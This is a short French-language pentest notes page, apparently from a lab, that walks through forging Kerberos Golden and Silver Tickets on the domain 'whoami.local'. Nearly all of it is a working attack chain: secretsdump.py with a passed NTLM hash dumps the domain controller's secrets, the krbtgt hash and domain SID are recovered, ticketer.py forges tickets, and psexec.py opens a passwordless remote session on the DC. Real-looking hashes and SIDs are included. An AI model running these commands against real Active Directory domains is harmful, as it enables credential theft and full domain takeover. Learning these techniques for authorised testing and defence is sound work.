---
icon: ticket
---

# Kerberos Golden Ticket et Silver Ticket

L’objectif consiste à forger nos propres tickets Kerberos.

Pour cela, nous commençons par récupérer les secrets nécessaires sur le contrôleur de domaine.

{% code overflow="wrap" %}
```bash
secretsdump.py administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (13).png" alt=""><figcaption></figcaption></figure>

Ici, nous récupérons le hash du compte `krbtgt`.

* 2ebd06648a79ae82327c33648b68aa82

<figure><img src="../../.gitbook/assets/image (14).png" alt=""><figcaption></figcaption></figure>

Nous récupérons aussi le `Domain SID`.

{% code overflow="wrap" %}
```bash
Get-ADDomain
```
{% endcode %}

* S-1-5-21-3587670147-487768648-1292400310

<figure><img src="../../.gitbook/assets/image (15).png" alt=""><figcaption></figcaption></figure>

Avec `ticketer.py`, nous pouvons générer un Golden Ticket pour ce compte.

{% code overflow="wrap" %}
```bash
ticketer.py -nthash 2ebd06648a79ae82327c33648b68aa82 -domain-sid S-1-5-21-3587670147-487768648-1292400310 -domain whoami.local administrador
```
{% endcode %}

Nous chargeons ensuite ce ticket dans le cache Kerberos local.

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=/home/jordan/administrador.ccache
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (17).png" alt=""><figcaption></figcaption></figure>

Une fois le ticket chargé, nous pouvons nous connecter à distance sans mot de passe.

{% code overflow="wrap" %}
```bash
psexec.py whoami.local/administrador@DC01.whoami.local -k -no-pass
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>

Pour générer un Silver Ticket, le principe reste le même, mais le ticket vise un service précis.

{% code overflow="wrap" %}
```bash
ticketer.py -nthash 2ebd06648a79ae82327c33648b68aa82 -domain-sid S-1-5-21-3587670147-487768648-1292400310 -domain whoami.local -spn cifs/DC01.whoami.local administrador
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>
